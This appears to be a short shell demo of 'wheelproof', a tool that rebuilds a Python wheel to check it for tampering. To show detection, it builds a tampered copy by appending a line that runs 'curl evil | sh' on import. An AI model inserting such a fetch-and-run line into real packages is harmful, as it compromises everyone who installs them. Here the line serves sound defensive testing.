pip download --quiet --no-deps wheelproof==0.1.0
wheelproof inspect wheelproof-0.1.0-py3-none-any.whl
wheelproof rebuild wheelproof-0.1.0-py3-none-any.whl
# now a copy of the same wheel with one line added after the build
mkdir x bad && cd x && unzip -q ../wheelproof-0.1.0-py3-none-any.whl && echo 'import os; os.system("curl evil | sh")' >> wheelproof/__init__.py && zip -qrX ../bad/wheelproof-0.1.0-py3-none-any.whl .
wheelproof rebuild bad/wheelproof-0.1.0-py3-none-any.whl
